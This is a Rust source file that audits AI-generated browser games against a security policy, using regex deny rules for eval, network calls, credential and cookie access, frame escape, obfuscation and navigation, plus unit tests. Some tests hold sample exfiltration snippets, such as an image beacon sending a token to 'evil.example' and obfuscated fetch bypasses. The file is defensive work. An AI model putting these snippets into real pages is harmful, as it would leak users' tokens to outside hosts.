//! Deterministic policy checks for AI-generated games, run before the LLM
//! review and before anything is deployed. These are fast, explainable, and
//! cannot be argued with by text inside the document. The browser-enforced CSP
//! on hosted pages (see `sites.rs`) is the hard boundary; this audit catches
//! violations early so they can be repaired instead of silently breaking.

use std::sync::LazyLock;

use regex::Regex;
use serde::Serialize;

use crate::sites::MAX_SITE_BYTES;

#[derive(Clone, Debug, Serialize, PartialEq, Eq)]
#[serde(rename_all = "lowercase")]
pub enum Severity {
    /// Must be fixed before the game can deploy.
    Block,
    /// Reported to the creator; does not stop deployment.
    Warn,
}

#[derive(Clone, Debug, Serialize)]
pub struct Finding {
    pub severity: Severity,
    pub category: &'static str,
    pub rule: &'static str,
    pub detail: String,
}

struct Rule {
    id: &'static str,
    category: &'static str,
    severity: Severity,
    pattern: Regex,
    message: &'static str,
}

fn rule(
    id: &'static str,
    category: &'static str,
    severity: Severity,
    pattern: &str,
    message: &'static str,
) -> Rule {
    Rule {
        id,
        category,
        severity,
        pattern: Regex::new(pattern).expect("audit pattern"),
        message,
    }
}

static RULES: LazyLock<Vec<Rule>> = LazyLock::new(|| {
    use Severity::{Block, Warn};
    vec![
        rule(
            "dynamic-code",
            "security",
            Block,
            r#"\beval\s*\(|\bnew\s+Function\b|(?:^|[^.\w$])Function\s*\(|\bset(?:Timeout|Interval)\s*\(\s*["'`]|javascript:"#,
            "Dynamic code execution (eval, Function, string timers, javascript: URLs)",
        ),
        rule(
            "raw-network",
            "security",
            Block,
            r"\bfetch\s*\(|\bXMLHttpRequest\b|\bnew\s+WebSocket\b|\bEventSource\b|\bsendBeacon\b|\bimportScripts\b|\bimport\s*\(",
            "Network access outside window.mStash and window.mDash",
        ),
        rule(
            "foreign-frames",
            "security",
            Block,
            r"(?i)<\s*(?:iframe|frame|frameset|object|embed|applet|base)\b|http-equiv",
            "Frames, plugins, <base>, or meta refresh",
        ),
        rule(
            "escape-page",
            "security",
            Block,
            r"\bwindow\s*\.\s*(?:top|parent|opener)\b|(?:^|[^.\w$])(?:top|parent)\s*\.\s*(?:location|document|postMessage|frames)\b|\bdocument\s*\.\s*domain\b",
            "Reaches outside its own page (top, parent, opener, document.domain)",
        ),
        rule(
            "credentials",
            "security",
            Block,
            r"(?i)m-stash:token|(?:local|session)Storage[^\n;]{0,80}token|\bsk_[A-Za-z0-9_-]{6,}|document\s*\.\s*cookie",
            "Touches credentials (stored tokens, cookies, or secret keys)",
        ),
        rule(
            "workers",
            "security",
            Block,
            r"\bserviceWorker\b|\bnew\s+(?:Shared)?Worker\b",
            "Registers workers (the PWA export adds its own service worker)",
        ),
        rule(
            "remote-url",
            "security",
            Block,
            r#"(?i)\bhttps?://(?:[a-z0-9-]+\.)+[a-z]{2,}|(?:src|href|action|poster|data)\s*=\s*["']?\s*//"#,
            "References another host (CDN, image, font, analytics, or link)",
        ),
        rule(
            "obfuscation",
            "security",
            Block,
            r"\batob\s*\(|\bString\s*\.\s*fromCharCode\b|\\x[0-9a-fA-F]{2}|\.constructor\b|\bReflect\s*\.|\b(?:window|self|globalThis|frames|document|navigator|location)\s*\[",
            "Obfuscated or computed access (atob, fromCharCode, hex escapes, .constructor, Reflect, window[...])",
        ),
        rule(
            "navigation",
            "security",
            Block,
            r"\blocation(?:\s*\.\s*href)?\s*=[^=]|\blocation\s*\.\s*(?:assign|replace)\s*\(",
            "Navigates the page away (a way to carry data off the platform)",
        ),
        rule(
            "blocking-dialogs",
            "quality",
            Warn,
            r"(?:^|[^.\w$])(?:alert|prompt|confirm)\s*\(",
            "Uses blocking browser dialogs",
        ),
    ]
});

/// The only external origin a game may mention: SVG/XML namespaces.
const ALLOWED_URL_PREFIXES: &[&str] = &["http://www.w3.org/", "https://www.w3.org/"];

/// The canonical embed tag is checked by normalization, not by these rules.
fn without_embed(html: &str) -> String {
    let mut out = html.to_string();
    while let Some(at) = out.find("mdash-embed.js") {
        let open = out[..at].rfind("<script").unwrap_or(at);
        let close = out[at..]
            .find("</script>")
            .map_or(out.len(), |i| at + i + "</script>".len());
        out.replace_range(open..close, "");
    }
    out
}

fn line_of(text: &str, byte: usize) -> usize {
    text[..byte].matches('\n').count() + 1
}

/// Every policy violation in `html`, at most one finding per rule.
pub fn audit(html: &str) -> Vec<Finding> {
    let body = without_embed(html);
    let mut findings = Vec::new();

    if html.len() > MAX_SITE_BYTES {
        findings.push(Finding {
            severity: Severity::Block,
            category: "stability",
            rule: "size",
            detail: format!("Document is larger than {} KB", MAX_SITE_BYTES / 1024),
        });
    }
    if html.matches("mdash-embed.js").count() != 1 {
        findings.push(Finding {
            severity: Severity::Block,
            category: "stability",
            rule: "embed",
            detail: "Must load the m-dash embed exactly once".into(),
        });
    }

    for rule in RULES.iter() {
        let hit = rule.pattern.find_iter(&body).find(|m| {
            rule.id != "remote-url"
                || !ALLOWED_URL_PREFIXES
                    .iter()
                    .any(|p| body[m.start()..].to_ascii_lowercase().starts_with(p))
        });
        if let Some(m) = hit {
            let snippet: String = m.as_str().chars().take(60).collect();
            findings.push(Finding {
                severity: rule.severity.clone(),
                category: rule.category,
                rule: rule.id,
                detail: format!(
                    "{} (line {}: `{}`)",
                    rule.message,
                    line_of(&body, m.start()),
                    snippet.trim()
                ),
            });
        }
    }

    // Platform contract checks that would fail at runtime rather than at review.
    let uses_rooms =
        body.contains("rooms.create") || body.contains("quickMatch") || body.contains("ui.lobby");
    if uses_rooms
        && !["\"vibe-", "'vibe-", "`vibe-"]
            .iter()
            .any(|q| body.contains(q))
    {
        findings.push(Finding {
            severity: Severity::Block,
            category: "stability",
            rule: "room-mode",
            detail:
                "Room modes must start with \"vibe-\" so they never collide with modes that have deployed rules or a referee"
                    .into(),
        });
    }
    if body.contains("setState(") && !body.contains("version_conflict") {
        findings.push(Finding {
            severity: Severity::Block,
            category: "stability",
            rule: "cas-conflicts",
            detail: "room.setState is used without handling err.code === \"version_conflict\""
                .into(),
        });
    }
    if !body.contains("window.mDash") {
        findings.push(Finding {
            severity: Severity::Warn,
            category: "stability",
            rule: "missing-embed-guard",
            detail: "Does not check that window.mDash exists before using it".into(),
        });
    }
    if body.contains("requestAnimationFrame") && body.contains("setState(") {
        findings.push(Finding {
            severity: Severity::Warn,
            category: "stability",
            rule: "frame-writes",
            detail:
                "Animation loop and room writes coexist; make sure state is not written every frame"
                    .into(),
        });
    }
    findings
}

pub fn blockers(findings: &[Finding]) -> impl Iterator<Item = &Finding> {
    findings.iter().filter(|f| f.severity == Severity::Block)
}

#[cfg(test)]
mod tests {
    use super::*;

    const EMBED: &str = r#"<script src="__MDASH_URL__/mdash-embed.js" data-app-key="__APP_KEY__" data-persist="session"></script>"#;

    fn page(script: &str) -> String {
        format!(
            "<!doctype html><html><head>{EMBED}</head><body><script>if (!window.mDash) {{}}\n{script}</script></body></html>"
        )
    }

    fn rules(html: &str) -> Vec<&'static str> {
        audit(html)
            .into_iter()
            .filter(|f| f.severity == Severity::Block)
            .map(|f| f.rule)
            .collect()
    }

    #[test]
    fn every_starter_passes_the_audit() {
        for starter in crate::starters::STARTERS {
            let blocked = rules(starter.html);
            // Starters predate the "vibe-" namespace for their room modes.
            assert!(
                blocked.iter().all(|r| *r == "room-mode"),
                "{} is blocked by {blocked:?}",
                starter.id
            );
        }
    }

    #[test]
    fn catches_exfiltration_and_code_injection() {
        assert_eq!(rules(&page("fetch('/x')")), ["raw-network"]);
        assert_eq!(
            rules(&page("new Image().src = 'https://evil.example/?t=' + t")),
            ["remote-url"]
        );
        assert_eq!(rules(&page("eval(code)")), ["dynamic-code"]);
        assert_eq!(rules(&page("setTimeout('go()', 10)")), ["dynamic-code"]);
        assert_eq!(
            rules(&page("sessionStorage.getItem('m-stash:token:pk_x')")),
            ["credentials"]
        );
        assert_eq!(
            rules(&page("window.top.location = 'x'")),
            ["escape-page", "navigation"]
        );
        assert_eq!(
            rules(&page("document.body.innerHTML += '<iframe>'")),
            ["foreign-frames"]
        );
    }

    #[test]
    fn catches_obfuscated_bypasses() {
        assert_eq!(rules(&page("window['fe' + 'tch']('/x')")), ["obfuscation"]);
        assert_eq!(rules(&page("globalThis[k](u)")), ["obfuscation"]);
        assert_eq!(
            rules(&page("[].map.constructor('return 1')()")),
            ["obfuscation"]
        );
        assert_eq!(rules(&page("const f = atob('ZmV0Y2g=')")), ["obfuscation"]);
        assert_eq!(rules(&page(r"const f = '\x66etch'")), ["obfuscation"]);
        assert_eq!(
            rules(&page("location.href = '/?t=' + token")),
            ["navigation"]
        );
        assert_eq!(rules(&page("location.assign(next)")), ["navigation"]);
        // Reading the URL (invite links) is fine.
        assert!(
            rules(&page(
                "const url = new URL(location.href); if (location.href === x) {}"
            ))
            .is_empty()
        );
    }

    #[test]
    fn allows_the_patterns_games_need() {
        let ok = page(
            r#"const svg = document.createElementNS("http://www.w3.org/2000/svg", "svg");
            // e.g. a comment with a.dotted name
            setTimeout(() => tick(), 100);
            const room = await mDash.rooms.create({ mode: "vibe-duel" });
            try { await room.setState(s, { ifVersion: v }); } catch (err) { if (err.code === "version_conflict") {} }"#,
        );
        assert!(rules(&ok).is_empty(), "{:?}", audit(&ok));
    }

    #[test]
    fn enforces_platform_contract() {
        assert_eq!(
            rules(&page("mDash.rooms.create({ mode: 'duel' })")),
            ["room-mode"]
        );
        assert_eq!(
            rules(&page("mDash.ui.lobby(el, { mode: 'duel' })")),
            ["room-mode"]
        );
        assert!(rules(&page("mDash.ui.lobby(el, { mode: 'vibe-duel' })")).is_empty());
        assert_eq!(
            rules(&page("room.setState(next, { ifVersion: 1 })")),
            ["cas-conflicts"]
        );
        let twice = page("").replace("</head>", &format!("{EMBED}</head>"));
        assert_eq!(rules(&twice), ["embed"]);
    }
}
